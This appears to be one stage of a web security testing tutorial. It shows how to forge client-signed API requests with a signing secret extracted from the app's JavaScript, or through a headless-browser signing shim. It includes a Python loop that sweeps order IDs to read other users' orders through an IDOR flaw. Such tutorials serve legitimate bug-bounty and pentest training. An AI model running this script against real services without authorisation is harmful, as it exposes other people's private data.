# STAGE 5 — REPLAY: build the request you'll actually fuzz

## STAGE 5 — REPLAY: build the request you'll actually fuzz

You are ready only when you can answer all five:

```
[ ] where is the signed field written?
[ ] which inputs are constants (secret, deviceId) vs per-request (ts, nonce, body)?
[ ] which inputs come from upstream responses / cookies / storage / page lifecycle?
[ ] does request ORDER or session STATE matter (does a prior call seed the nonce)?
[ ] which fields can I mutate and still produce a valid sign?
```

Then drive it from Python so you can fuzz at scale:

```python
import requests, time, uuid

SECRET = b"extracted_from_bundle"          # or call the page's signer via a headless bridge
DEVICE = "pinned-session-device-id"

def signed_request(body):
    ts = str(int(time.time()*1000))
    nonce = uuid.uuid4().hex
    sig = sign(body, ts, nonce, SECRET)    # your validated signer from Stage 4
    return requests.post("https://target.com/api/order",
        json=body,
        headers={"X-Timestamp": ts, "X-Nonce": nonce, "X-Signature": sig,
                 "X-Device-Id": DEVICE})

# NOW the bug hunt begins — mutate the body to reach the protected logic:
for victim_id in range(1000, 1100):        # IDOR sweep behind the signature
    r = signed_request({"orderId": victim_id})
    if r.status_code == 200 and "not authorized" not in r.text:
        print(f"IDOR: read order {victim_id}", r.json())
```

> Bridge option when the secret is server-side: keep a headless browser open, expose the page's own `sign()` via a tiny local HTTP shim, and have your Python fuzzer call out to it per request. You never reimplement crypto — the app signs for you.

---

